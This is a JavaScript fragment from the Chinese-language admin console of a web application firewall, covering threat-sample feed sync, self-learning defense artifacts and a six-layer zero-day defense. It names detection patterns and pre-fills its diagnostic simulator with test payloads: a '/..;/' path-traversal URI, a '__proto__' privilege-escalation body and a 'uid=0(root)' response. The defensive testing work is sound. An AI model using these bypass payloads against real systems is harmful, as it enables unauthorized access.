      const customUrl = field('自定义 HTTPS 标本列表 URL（每行一条载荷）', '', { mono: true, placeholder: 'https://mirror.example.com/waf-corpus/daily.txt' });
      const addCustomBtn = button('+ 添加自定义标本同步源', () => {
        const u = customUrl.input.value.trim();
        if (!/^https:\/\//i.test(u)) { ctx.toast('自定义同步源必须为安全的 https:// URL', 'error'); return; }
        feedItems.push({
          id: `custom-${Date.now()}`,
          name: customName.input.value.trim() || '自定义威胁标本源',
          source_key: 'custom',
          url: u,
          attack_type: 'auto',
          label: 1,
          enabled: true,
          max_items: 100,
          last_status: 'pending',
        });
        customName.input.value = '';
        customUrl.input.value = '';
        renderFeedCards();
        ctx.toast('已加入同步源列表，请点击下方「保存同步源与调度策略」生效');
      }, 'sm');

      const saveFeedsBtn = button('保存同步源与镜像防投毒策略', null, 'primary sm'); saveFeedsBtn.type = 'submit';
      append(fForm,
        antiPoisonBanner,
        tAutoSync.wrap, tAug.wrap, tCross.wrap,
        append(el('div', 'form-grid'), mirrorSel.wrap, customMirrorInp.wrap, shInp.wrap, smInp.wrap, capInp.wrap),
        append(el('div', 'stack'),
          append(el('div', 'row'), el('strong', '', `全部权威标本同步源（${feedItems.length} 个 · 限高滚动框）`), el('div', 'spacer'), feedSearch),
          feedListWrap
        ),
        append(el('div', 'form-grid'), customName.wrap, customUrl.wrap),
        append(el('div', 'actions'), addCustomBtn, saveFeedsBtn)
      );
      fForm.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(saveFeedsBtn, async () => {
          try {
            await api('/api/v1/semantic/smart/feeds', {
              method: 'PUT',
              body: {
                auto_sync_enabled: tAutoSync.input.checked,
                sync_hour: Number(shInp.input.value),
                sync_minute: Number(smInp.input.value),
                ai_augment_enabled: tAug.input.checked,
                cross_verify_mirrors: tCross.input.checked,
                mirror_profile: mirrorSel.input.value,
                custom_mirror_base: customMirrorInp.input.value.trim(),
                max_new_per_day: Number(capInp.input.value) || 600,
                feeds: feedItems,
              },
            });
            ctx.toast('全球标本库可信镜像与防投毒调度策略已保存');
            await ctx.reload();
          } catch (err) { formFeedback(fForm, err); }
        });
      });

      const syncTbl = table(
        ['日期桶', '触发方式', '镜像策略', '成功源 / 双源验真', '拉取原始', '新增去重', 'AI 变体增强', '模型代际', '摘要'],
        syncRuns.map(r => [
          el('code', '', r.date_bucket || '-'),
          badge(r.trigger === 'scheduled' ? '每日定时' : '手动同步', 'info'),
          badge(r.mirror_profile || 'auto_cn_safe', 'info'),
          `${number(r.sources_succeeded || 0)}/${number(r.sources_attempted || 0)}（验真 ${number(r.cross_verified_count || 0)}）`,
          number(r.fetched_raw || 0),
          badge(String(r.added_today || 0), r.added_today > 0 ? 'good' : ''),
          badge(String(r.augmented_count || 0), r.augmented_count > 0 ? 'info' : ''),
          el('code', '', `Gen #${r.new_generation || 1}`),
          el('span', 'small', r.summary || '-'),
        ]),
        '尚无在线同步记录，可点击右上角「立即在线同步全球标本并 AI 训练」或等待每日定时执行。'
      );

      pane.replaceChildren(
        panel('每日自动更新全球标本库 & AI 变体训练配置', `当前标本总量 ${number(syncInfo.combined_total || 0)} 条（内置扩容基线 ${number(syncInfo.builtin_total || 0)} + 在线每日同步 ${number(syncInfo.synced_total || 0)}）· 支持内网离线安全降级`, append(el('div', 'panel-body'), fForm), syncBtn),
        panel('每日全球标本同步审计日志', '记录每次同步拉取条数、SHA-256 去重入库数与 AI 防御变体合成数', syncTbl)
      );
    } else if (activeTab === 'modules') {
      const presetCards = append(
        el('div', 'sl-presets-3'),
        ...[
          ['observe', '观察模式', '仅记录攻击告警与词法 AST 证据，不阻断任何业务请求，适合新站点上线灰度期。', currentTpl === 'observe'],
          ['default', '平衡防护（推荐）', 'SQL/XSS 词法 AST + 15 模块中灵敏度阻断，在极低误报率下拦截绝大多数已知与变形攻击。', currentTpl === 'default' || currentTpl === 'internet'],
          ['high_defense', '高强度防护', '全量 15 模块开启高灵敏度严格判定，适合攻防演练、金融核心业务或遭受持续攻击期间。', currentTpl === 'high_defense' || currentTpl === 'finance'],
        ].map(([tpl, title, desc, isOn]) => {
          const c = el('button', `sl-preset-card${isOn ? ' active' : ''}`);
          c.type = 'button';
          append(c, append(el('h3'), document.createTextNode(title), isOn ? badge('当前生效', 'good') : null), el('p', '', desc));
          c.addEventListener('click', () => applyTemplate(tpl, title));
          return c;
        })
      );

      const matrix = el('div', 'sl-matrix');
      const renderMatrix = () => {
        matrix.replaceChildren();
        mods.forEach(m => {
          const cur = stateOf(m);
          const card = el('div', `sl-mod-card${cur !== 'off' ? ' on' : ''}`);
          const seg = el('div', 'sl-seg-group');
          [
            ['off', '关闭', 'tone-muted', { mode: 'off', level: 'medium' }],
            ['observe', '观察', 'tone-warn', { mode: 'observe', level: 'medium' }],
            ['balanced', '平衡', '', { mode: 'block', level: 'medium' }],
            ['strict', '高强', 'tone-bad', { mode: 'block', level: 'high' }],
          ].forEach(([k, lbl, tone, nextCfg]) => {
            const b = el('button', `sl-seg-btn${cur === k ? ' active ' + tone : ''}`, lbl);
            b.type = 'button';
            b.addEventListener('click', async () => {
              const prev = { mode: m.mode, level: m.level };
              m.mode = nextCfg.mode; m.level = nextCfg.level;
              renderMatrix();
              try {
                await saveModules();
                ctx.toast(`「${m.name}」已切换为${lbl}并实时热生效`);
              } catch (e) {
                m.mode = prev.mode; m.level = prev.level;
                renderMatrix();
                ctx.toast(e.message, 'error');
              }
            });
            seg.append(b);
          });
          append(card,
            append(el('div', 'sl-mod-head'), el('strong', '', m.name), el('code', 'small', m.id)),
            append(el('div', 'row'), seg)
          );
          matrix.append(card);
        });
      };
      renderMatrix();

      pane.replaceChildren(
        panel('语义防护策略预设', '一键切换全站语义防护强度，实时原子生效', append(el('div', 'panel-body'), presetCards), button('词法 AST 误报调试器', () => ctx.navigate('crs4'), 'sm')),
        panel('15 大语义分析防护模块', `内化词法 AST + 外部热更特征包 (${packs.length} 个已载入) · 单击卡片内分段按钮即时保存`, append(el('div', 'panel-body'), matrix))
      );
    } else if (activeTab === 'history') {
      const runTbl = table(
        ['日期桶', '触发方式', '吸收当日样本', '已排除非当日', '状态', '代际变更', '摘要'],
        dailyRuns.map(r => [
          el('code', '', r.date_bucket || '-'),
          badge(r.trigger === 'scheduled' ? '每日定时' : '手动触发', 'info'),
          `${number(r.today_total_samples || 0)}（攻 ${number(r.today_attack_samples || 0)} / 良 ${number(r.today_benign_samples || 0)}）`,
          badge(String(r.skipped_non_today_samples || 0), r.skipped_non_today_samples > 0 ? 'warn' : ''),
          badge(r.status === 'promoted' ? '已晋升上线' : (r.status === 'rejected_fp_gate' ? '误报门禁拒绝' : '今日无新样本'), r.status === 'promoted' ? 'good' : (r.status === 'rejected_fp_gate' ? 'bad' : '')),
          el('code', '', `Gen #${r.prev_generation || 1} → #${r.new_generation || 1}`),
          el('span', 'small', r.summary || '-'),
        ]),
        '尚无每日学习执行记录，收录今日样本后点击「立即执行今日 AI 样本学习」或等待每日自动任务运行。'
      );

      const curGen = eng.generation || 1;
      const genTbl = table(
        ['模型代际', '训练标本总量', '自学习指纹 / 词元', '全球语料 F1 / 误报率', '操作'],
        generations.map(g => [
          append(el('div', 'row'), el('strong', '', `Gen #${g.generation}`), g.generation === curGen ? badge('当前生效', 'good') : null),
          number(g.trained_samples || 0),
          `${number(g.learned_fingerprints || 0)} 指纹 / ${number(g.learned_tokens || 0)} 词元`,
          `${(((g.metrics && g.metrics.f1) || 0) * 100).toFixed(1)}% / ${(((g.metrics && g.metrics.fpr) || 0) * 100).toFixed(2)}%`,
          g.generation === curGen
            ? badge('运行中', 'good')
            : button(`回滚至 Gen #${g.generation}`, async () => {
                if (!await confirmAction('回滚智能语义模型', `确认将线上智能语义模型原子回滚至 Gen #${g.generation}？`)) return;
                try {
                  await api('/api/v1/semantic/smart/rollback', { method: 'POST', body: { generation: g.generation } });
                  ctx.toast(`已原子回滚至 Gen #${g.generation}`);
                  await ctx.reload();
                } catch (err) { ctx.toast(err.message, 'error'); }
              }, 'sm'),
        ]),
        '暂无代际快照'
      );

      pane.replaceChildren(
        panel('每日自动学习运行审计（严格仅学当日样本）', '每次学习均记录吸收的当日样本数、显式跳过的非当日样本数与零误报门禁结果', runTbl),
        panel('智能语义模型代际快照与一键回滚', '基于 RCU atomic.Pointer 原子热切换，回滚零丢包零中断', genTbl)
      );
    } else if (activeTab === 'samples') {
      const smpTbl = table(
        ['日期桶', '标注', '威胁分类', '来源', '状态', '载荷摘录'],
        recentToday.map(s => [
          el('code', '', s.date_bucket || todayDate),
          badge(s.label === 1 ? '攻击 / 绕过' : '正常 / 误报', s.label === 1 ? 'bad' : 'good'),
          badge(s.attack_type || 'generic', 'info'),
          el('span', 'small', s.source || '-'),
          badge(s.learned ? '已学习迭代' : '待今日学习', s.learned ? 'good' : 'warn'),
          el('code', 'small', (s.payload || '').slice(0, 96)),
        ]),
        `今日 (${todayDate}) 尚无新增样本，网关拦截攻击后将自动收录，或可在总控页手动回灌。`
      );
      pane.replaceChildren(panel(`今日 (${todayDate}) 样本桶实时明细`, '仅展示当日桶内样本；非当日历史样本已严格隔离，不会参与今日训练', smpTbl));
    }
  }

  draw();
  target.replaceChildren(root);
}

/* ==================== 17) 全防御自学习与自迭代中心 (#/autoevolve) ==================== */
async function slAutoEvolve(target, ctx) {
  const st = await ctx.get('/api/v1/autoevolve');
  if (!ctx.active()) return;
  const cfg = st.config || {};
  const domainStats = st.domain_stats || {};
  const artifacts = list(st.artifacts);
  const incidents = list(st.incidents);
  const history = list(st.history);

  const domainMeta = [
    ['semantic', '语义分析模块', '热注入词法/语义特征包，即时拦截变形与新型绕过'],
    ['rules_crs', 'SecLang / CRS 规则', '自动合成 RE2 线性安全 SecRule 虚拟补丁'],
    ['cc_bot', 'CC / Bot 防护', '自学习恶意自动化 UA 与高频攻击接口挑战'],
    ['cms_upload', 'CMS / 敏感入口', '动态封堵新型探测路径与高危管理入口'],
    ['response_dlp', '响应 DLP 外泄', '学习响应侧敏感信息与异常回显特征'],
    ['baseline_fusion', '基线与融合权重', '在安全硬边界内动态微调受绕过模块置信权重'],
    ['runtime_immune', 'RASP / HIPS 免疫', '运行时探针捕获绕过后自动反哺边界网关免疫'],
  ];

  let activeTab = 'overview';
  const root = el('div', 'stack');
  const pane = el('div', 'stack');

  const kpis = append(el('div', 'kpi-strip kpi-4'),
    ...[
      ['当前迭代代次', `Gen #${st.generation || 0}`, `零误报基线库 ${number(st.benign_corpus_len)} 条`],
      ['生效自学习防御产物', number(st.active_artifacts), `模式：${cfg.mode === 'auto' ? '全自动免疫' : '半自动复核'}`],
      ['待复核候选产物', number(st.pending_artifacts), '通过零误报沙箱门禁'],
      ['自学习拦截总计', number(st.total_blocks), `已学习事件 ${number(st.incidents_count)} 起`],
    ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
  );

  function draw() {
    root.replaceChildren(
      kpis,
      tabBar([
        ['overview', '7 大防御域总控', domainMeta.length],
        ['ingest', '绕过 / 攻击回灌学习'],
        ['artifacts', '自学习迭代产物', artifacts.length],
        ['history', '代次历史与回滚', history.length],
      ], activeTab, k => { activeTab = k; draw(); }),
      pane
    );

    if (activeTab === 'overview') {
      const form = el('form', 'stack');
      const enabledSet = new Set(list(cfg.enabled_domains));
      const tEn = toggle('启用全防御自学习与自迭代内核', '实时从遭受攻击与被绕过事件中提取防御特征，经零误报沙箱校验后自动升级所有启用域。', cfg.enabled);
      const tBypass = toggle('绕过事件即时免疫（Bypass Immediate Learn）', 'RASP 捕获绕过、响应外泄或人工上报漏报时，首次即触发跨模块防御合成。', cfg.bypass_immediate_learn);
      const tZeroFP = toggle('强制零误报回归沙箱门禁', '任何候选规则若对内置正常业务流量产生哪怕 1 条误报，均自动拒绝上线。', cfg.require_zero_benign_fp);
      const modeSel = field('迭代发布模式', cfg.mode || 'auto', {
        choices: [['auto', '全自动免疫迭代（沙箱 0 误报即热生效）'], ['semi_auto', '半自动人工复核（进入待审队列确认后发布）']],
      });
      const clusterInp = field('常规攻击聚类触发阈值（次）', cfg.min_attack_cluster_to_rule || 3, { type: 'number', min: 1, max: 100 });
      const ttlInp = field('自学习产物默认衰减 TTL（小时）', cfg.artifact_ttl_hours || 168, { type: 'number', min: 1, max: 8760 });

      const domGrid = el('div', 'sl-matrix');
      const domChecks = {};
      domainMeta.forEach(([key, name, desc]) => {
        const ds = domainStats[key] || {};
        const checked = enabledSet.size === 0 || enabledSet.has(key);
        const card = el('div', `sl-mod-card${checked ? ' on' : ''}`);
        const sw = el('input'); sw.type = 'checkbox'; sw.checked = checked; sw.setAttribute('role', 'switch'); sw.setAttribute('aria-label', name);
        domChecks[key] = sw;
        append(card,
          append(el('div', 'sl-mod-head'), el('strong', '', name), sw),
          el('p', 'small', desc),
          append(el('div', 'row'),
            badge(`生效 ${number(ds.active || 0)}`, ds.active > 0 ? 'good' : ''),
            badge(`待审 ${number(ds.pending || 0)}`, ds.pending > 0 ? 'warn' : ''),
            badge(`拦截 ${number(ds.hits || 0)}`, ds.hits > 0 ? 'bad' : 'info')
          )
        );
        domGrid.append(card);
      });

      const saveBtn = button('保存全防御自迭代策略', null, 'primary sm'); saveBtn.type = 'submit';
      append(form, tEn.wrap, tBypass.wrap, tZeroFP.wrap, append(el('div', 'form-grid'), modeSel.wrap, clusterInp.wrap, ttlInp.wrap), domGrid, append(el('div', 'actions'), saveBtn));
      form.addEventListener('submit', async e => {
        e.preventDefault();
        const enabled_domains = Object.entries(domChecks).filter(([, sw]) => sw.checked).map(([k]) => k);
        await busy(saveBtn, async () => {
          try {
            await api('/api/v1/autoevolve/config', {
              method: 'PUT',
              body: {
                enabled: tEn.input.checked,
                mode: modeSel.input.value,
                enabled_domains,
                min_attack_cluster_to_rule: Number(clusterInp.input.value) || 3,
                bypass_immediate_learn: tBypass.input.checked,
                max_active_artifacts: cfg.max_active_artifacts || 512,
                artifact_ttl_hours: Number(ttlInp.input.value) || 168,
                require_zero_benign_fp: tZeroFP.input.checked,
              },
            });
            ctx.toast('全防御自迭代引擎配置已实时生效');
            await ctx.reload();
          } catch (err) { formFeedback(form, err); }
        });
      });
      pane.replaceChildren(panel('7 大防御域自迭代总控', '不限于语义分析：同步覆盖规则、CMS、CC/Bot、DLP、融合权重与 RASP 免疫', append(el('div', 'panel-body'), form)));
    } else if (activeTab === 'ingest') {
      const form = el('form', 'stack');
      const kind = field('学习事件类型', 'bypass_detected', {
        choices: [
          ['bypass_detected', '被绕过 / 漏报攻击 (bypass_detected · 即时学习)'],
          ['rasp_caught', 'RASP / HIPS 运行时拦截绕过 (rasp_caught · 边界免疫)'],
          ['response_leak', '响应侧敏感外泄样本 (response_leak · DLP 进化)'],
          ['attack_observed', '已拦截攻击聚类加固 (attack_observed)'],
        ],
      });
      const atype = field('攻击类别', 'rce', { choices: [['sqli', 'SQL 注入'], ['xss', 'XSS 跨站'], ['rce', '命令/代码执行'], ['lfi', '文件包含/路径穿越'], ['ssrf', 'SSRF'], ['deserialization', '反序列化'], ['cms_probe', 'CMS 敏感探测'], ['bot_evasion', '恶意 Bot 绕过'], ['data_leak', '响应外泄']] });
      const siteInp = field('目标站点 ID（留空表示全局生效）', '', { placeholder: '例如：shop-prod' });
      const pathInp = field('请求路径 (URI Path)', '/internal/debug/console', { placeholder: '/api/...' });
      const uaInp = field('异常 User-Agent（可选）', '', { placeholder: '例如：CustomBypassBot/1.0' });
      const payloadInp = field('绕过特征载荷 / 外泄片段', '', { multiline: true, rows: 4, mono: true, full: true, placeholder: '输入观察到的绕过变体或敏感回显特征，系统将自动提取并经零误报回归沙箱校验' });
      const runBtn = button('立即执行多域自学习与沙箱验证', null, 'primary sm'); runBtn.type = 'submit';
      const outBox = el('div', 'stack sl-empty-collapse');

      append(form, append(el('div', 'form-grid'), kind.wrap, atype.wrap, siteInp.wrap, pathInp.wrap, uaInp.wrap), payloadInp.wrap, append(el('div', 'actions'), runBtn));
      form.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(runBtn, async () => {
          try {
            const res = await api('/api/v1/autoevolve/ingest', {
              method: 'POST',
              body: {
                kind: kind.input.value,
                source: 'operator',
                site_id: siteInp.input.value.trim(),
                method: 'POST',
                path: pathInp.input.value.trim(),
                user_agent: uaInp.input.value.trim(),
                payload: payloadInp.input.value.trim(),
                attack_type: atype.input.value,
              },
            });
            const created = list(res.artifacts);
            ctx.toast(`自学习完成：生成 ${created.length} 项跨模块防御产物`);
            outBox.replaceChildren(table(
              ['产物 ID', '防御域', '状态', '沙箱校验结果', '标题'],
              created.map(a => [el('span', 'mono small', a.id), badge(a.domain, 'info'), badge(a.status, a.status === 'active' ? 'good' : a.status === 'pending_review' ? 'warn' : 'bad'), a.sandbox?.summary || '—', a.title]),
              '未生成新产物（可能已存在相同特征或未达聚类阈值）'
            ));
          } catch (err) { formFeedback(form, err); }
        });
      });

      const incRows = incidents.slice(0, 12).map(i => [
        el('span', 'mono small', i.id),
        badge(i.kind, i.kind === 'bypass_detected' || i.kind === 'rasp_caught' ? 'bad' : 'info'),
        i.site_id || '全局',
        i.attack_type || '—',
        el('span', 'mono small', i.path || i.payload || '—'),
        badge(i.learned ? `已学习 (${list(i.artifact_ids).length})` : '观察聚类', i.learned ? 'good' : ''),
        date(i.occurred_at),
      ]);

      pane.replaceChildren(
        panel('攻击与绕过样本回灌自学习', '输入被绕过的变体或 RASP 捕获样本，引擎自动跨 7 大防御域合成并热更新', append(el('div', 'panel-body stack'), form, outBox)),
        panel('近期学习事件流', '自动记录网关拦截与绕过回灌事件', table(['事件 ID', '类型', '站点', '攻击类', '特征/路径', '学习状态', '时间'], incRows, '暂无学习事件'))
      );
    } else if (activeTab === 'artifacts') {
      const statusLabel = s => ({ active: '热生效中', pending_review: '待审核', rejected: '沙箱拒绝', rolled_back: '已回滚', expired: '已衰减' })[s] || s;
      const rows = artifacts.map(a => [
        append(el('div'), el('strong', 'mono small', a.id), el('div', 'sub', `Gen #${a.generation}`)),
        badge(a.domain, 'info'),
        append(el('div'), el('strong', '', a.title), el('div', 'sub', a.sandbox?.summary || a.reason || '—')),
        badge(statusLabel(a.status), a.status === 'active' ? 'good' : a.status === 'pending_review' ? 'warn' : 'bad'),
        el('strong', 'mono', number(a.hit_count)),
        append(el('div', 'actions'),
          a.status === 'pending_review' ? button('批准上线', async () => { await api(`/api/v1/autoevolve/artifacts/${a.id}/approve`, { method: 'POST', body: {} }); ctx.toast('迭代产物已热生效'); await ctx.reload(); }, 'primary sm') : null,
          a.status === 'pending_review' ? button('驳回', async () => { await api(`/api/v1/autoevolve/artifacts/${a.id}/reject`, { method: 'POST', body: {} }); ctx.toast('已驳回'); await ctx.reload(); }, 'danger sm') : null,
          a.status === 'active' ? button('回滚', async () => { await api(`/api/v1/autoevolve/artifacts/${a.id}/rollback`, { method: 'POST', body: {} }); ctx.toast('已回滚此自学习产物'); await ctx.reload(); }, 'danger sm') : null,
          a.seclang_rule ? button('规则原文', () => showDialog(`SecLang 虚拟补丁 · ${a.id}`, el('pre', '', a.seclang_rule)), 'sm') : null
        ),
      ]);
      pane.replaceChildren(panel('跨防御域自学习产物清单', '展示每一条由引擎自动合成并验证的防御升级项', table(['编号 / 代次', '防御域', '产物与零误报沙箱报告', '状态', '实时拦截', '操作'], rows, '尚未产生自学习防御产物，可在「绕过 / 攻击回灌学习」中立即验证')));
    } else {
      const rows = history.map(h => [
        el('strong', 'mono', `Gen #${h.generation}`),
        h.trigger || '—',
        number(h.active_count),
        date(h.created_at),
        h.generation === st.generation ? badge('当前代次', 'good') : button('回滚至此代次', async ev => {
          const btn = ev.currentTarget;
          if (!await confirmAction('回滚自迭代代次', `确认将全部自学习防御产物回滚至 Gen #${h.generation}？`)) return;
          await busy(btn, async () => {
            await api('/api/v1/autoevolve/rollback', { method: 'POST', body: { generation: h.generation } });
            ctx.toast(`已回滚至代次 Gen #${h.generation}`);
            await ctx.reload();
          });
        }, 'sm danger'),
      ]);
      pane.replaceChildren(panel('自迭代代次里程碑与一键回滚', '任何异常迭代均可秒级回滚，同时同步清理热加载语义包与 RCU 快照', table(['代次', '触发来源', '生效产物数', '时间', '操作'], rows, '暂无迭代代次历史'), button('全部重置回 Gen #0', async ev => {
        const btn = ev.currentTarget;
        if (!await confirmAction('重置自学习产物', '确认清空所有已激活的自学习防御产物并回到 Gen #0？')) return;
        await busy(btn, async () => {
          await api('/api/v1/autoevolve/rollback', { method: 'POST', body: { generation: 0 } });
          ctx.toast('已回滚至初始状态 Gen #0');
          await ctx.reload();
        });
      }, 'danger sm')));
    }
  }

  draw();
  target.replaceChildren(root);
}

/* ==================== 18) 6 层无签名 0day 纵深免疫防线 (#/zeroday) ==================== */
async function slZeroDay(target, ctx) {
  const res = await ctx.get('/api/v1/zeroday');
  if (!ctx.active()) return;
  const cfg = res.config || {};
  const st = res.stats || {};
  const byLayer = st.by_layer || {};

  const layers = [
    ['block_parser_differentials', 'parser_diff', 'L1 · 中间件解析差异与路由覆写阻断', '拦截 /..;/ 分号截断、X-Original-URL / X-Rewrite-URL 认证绕过及高频参数污染 (HPP)。'],
    ['block_deep_encoding_evasion', 'encoding_evasion', 'L2 · 多重嵌套编码与空字节截断异常', '识别双/三重百分号、Unicode 混淆及文本协议体中的 NUL 空字节绕过。'],
    ['block_unsafe_content_types', 'content_type', 'L3 · 高危序列化协议与二进制魔数门控', '从协议层拦截 Java/Hessian/AMF/PHP 原生序列化 MIME 与 0xACED0005 二进制头。'],
    ['block_gadget_and_proto_chain', 'gadget_chain', 'L4 · 通用 Gadget 链、原型污染与表达式 AST', '不依赖具体 CVE 编号，直接拦截 __proto__、ClassLoader、Runtime/ProcessBuilder、OGNL/SpEL 等通用利用原语。'],
    ['enforce_positive_json_bounds', 'positive_schema', 'L5 · 正向安全模型（JSON 深度与参数上限）', '强制约束最大 JSON 嵌套深度与查询参数数量，防未知解析器栈溢出与结构混淆 0day。'],
    ['block_egress_exploit_markers', 'egress_killswitch', 'L6 · 出站后利用结果熔断（Kill-Switch）', '即使未知 0day 绕过入站，响应体出现 uid=0/root:x:0:0/云凭据/私钥回显时立即熔断并反哺自学习。'],
  ];
  const activeLayers = layers.filter(([k]) => !!cfg[k]).length;

  const kpis = append(el('div', 'kpi-strip kpi-4'),
    ...[
      ['启用无签名防线', `${activeLayers} / 6 层`, cfg.mode === 'block' ? '在线阻断模式' : '观察审计模式'],
      ['实时检验请求数', number(st.evaluated_total), 'CVE 无关结构校验'],
      ['0day 启发式阻断', number(st.blocked_total), '自动反哺自学习内核'],
      ['观察命中记录', number(st.observed_total), '协同 RASP/HIPS 运行时兜底'],
    ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
  );

  const form = el('form', 'stack');
  const tEn = toggle('启用 6 层无签名 0day 纵深免疫防线', '开启后在无需任何已知 CVE 特征的情况下，从协议解析、编码、对象链、正向边界与出站结果 6 维度阻断未知漏洞利用链。', cfg.enabled);
  const tAutoFeed = toggle('命中后自动反哺「全防御自迭代中心」', '捕获到 0day 试探或出站异常后，自动合成语义包与虚拟补丁实现全站免疫。', cfg.auto_feed_evolution);
  const modeSel = field('0day 防线处置模式', cfg.mode || 'block', { choices: [['block', '阻断模式（高置信结构特征直接拦截）'], ['observe', '观察模式（仅记录告警与审计证据）']] });
  const maxDepth = field('正向安全：最大 JSON 嵌套深度', cfg.max_json_depth || 16, { type: 'number', min: 4, max: 64 });
  const maxParams = field('正向安全：单请求最大参数数', cfg.max_params || 128, { type: 'number', min: 16, max: 2048 });

  const layerGrid = el('div', 'sl-matrix');
  const layerSw = {};
  layers.forEach(([cfgKey, statKey, title, desc]) => {
    const on = !!cfg[cfgKey];
    const card = el('div', `sl-mod-card${on ? ' on' : ''}`);
    const sw = el('input'); sw.type = 'checkbox'; sw.checked = on; sw.setAttribute('role', 'switch'); sw.setAttribute('aria-label', title);
    layerSw[cfgKey] = sw;
    append(card,
      append(el('div', 'sl-mod-head'), el('strong', '', title), sw),
      el('p', 'small', desc),
      badge(`本层拦截 ${number(byLayer[statKey] || 0)} 次`, (byLayer[statKey] || 0) > 0 ? 'bad' : 'good')
    );
    layerGrid.append(card);
  });

  const saveBtn = button('保存 0day 纵深防线配置', null, 'primary sm'); saveBtn.type = 'submit';
  append(form,
    notice('安全工程边界说明：没有任何单一边界设备可以数学证明“100% 免疫所有业务逻辑 0day”；本防线通过「6 层无签名入站/出站拦截 + 词法 AST + RASP/HIPS 运行时 Sink 锁死 + 自迭代边界免疫」构建纵深防御，将未知 0day 的利用链路在多点切断。', 'info'),
    tEn.wrap, tAutoFeed.wrap,
    append(el('div', 'form-grid'), modeSel.wrap, maxDepth.wrap, maxParams.wrap),
    layerGrid,
    append(el('div', 'actions'), saveBtn, button('联动 RASP / HIPS 探针', () => ctx.navigate('probes'), 'sm'), button('前往全防御自迭代中心', () => ctx.navigate('autoevolve'), 'sm'))
  );
  form.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(saveBtn, async () => {
      try {
        const body = {
          enabled: tEn.input.checked,
          mode: modeSel.input.value,
          auto_feed_evolution: tAutoFeed.input.checked,
          max_json_depth: Number(maxDepth.input.value) || 16,
          max_params: Number(maxParams.input.value) || 128,
        };
        Object.entries(layerSw).forEach(([k, sw]) => { body[k] = sw.checked; });
        await api('/api/v1/zeroday', { method: 'PUT', body });
        ctx.toast('6 层无签名 0day 纵深免疫防线已实时生效');
        await ctx.reload();
      } catch (err) { formFeedback(form, err); }
    });
  });

  // Live Diagnostic Simulator
  const simForm = el('form', 'stack');
  const simURI = field('测试请求 URI', '/public/..;/admin/panel', {});
  const simCT = field('Content-Type', 'application/json', {});
  const simBody = field('测试请求体 (JSON / 文本)', '{"__proto__":{"isAdmin":true}}', { multiline: true, rows: 3, mono: true, full: true });
  const simOut = field('测试出站响应体（验证 L6 熔断）', 'uid=0(root) gid=0(root)', { multiline: true, rows: 2, mono: true, full: true });
  const simBtn = button('运行 6 层 0day 沙箱诊断', null, 'primary sm'); simBtn.type = 'submit';
  const simRes = el('div', 'stack sl-empty-collapse');
  append(simForm, append(el('div', 'form-grid'), simURI.wrap, simCT.wrap), simBody.wrap, simOut.wrap, append(el('div', 'actions'), simBtn), simRes);
  simForm.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(simBtn, async () => {
      try {
        const r = await api('/api/v1/zeroday/test', { method: 'POST', body: { method: 'POST', uri: simURI.input.value, content_type: simCT.input.value, body: simBody.input.value, outbound_body: simOut.input.value } });
        const allFinds = [...list(r.inbound?.findings), ...list(r.outbound?.findings)];
        simRes.replaceChildren(
          append(el('div', 'row'),
            badge(`入站裁决：${r.inbound?.action || 'allow'}`, r.inbound?.blocked ? 'bad' : 'good', true),
            badge(`出站裁决：${r.outbound?.action || 'allow'}`, r.outbound?.blocked ? 'bad' : 'good', true)
          ),
          table(['触发防线层', '规则标识', '严重度', '阻断依据'], allFinds.map(f => [badge(f.layer, 'info'), el('span', 'mono small', f.rule_id), badge(f.severity, 'bad'), f.reason]), '未触发 0day 启发式防线（正常请求）')
        );
      } catch (err) { formFeedback(simForm, err); }
    });
  });

  target.replaceChildren(append(
    el('div', 'stack'),
    kpis,
    panel('6 层无签名 0day 纵深免疫策略', 'CVE 无关结构化防线 · 修改后零重启即时生效', append(el('div', 'panel-body'), form)),
    panel('0day 防线在线沙箱诊断器', '无副作用验证解析差异、原型链、嵌套深度与出站熔断效果', append(el('div', 'panel-body'), simForm))
  ));
}
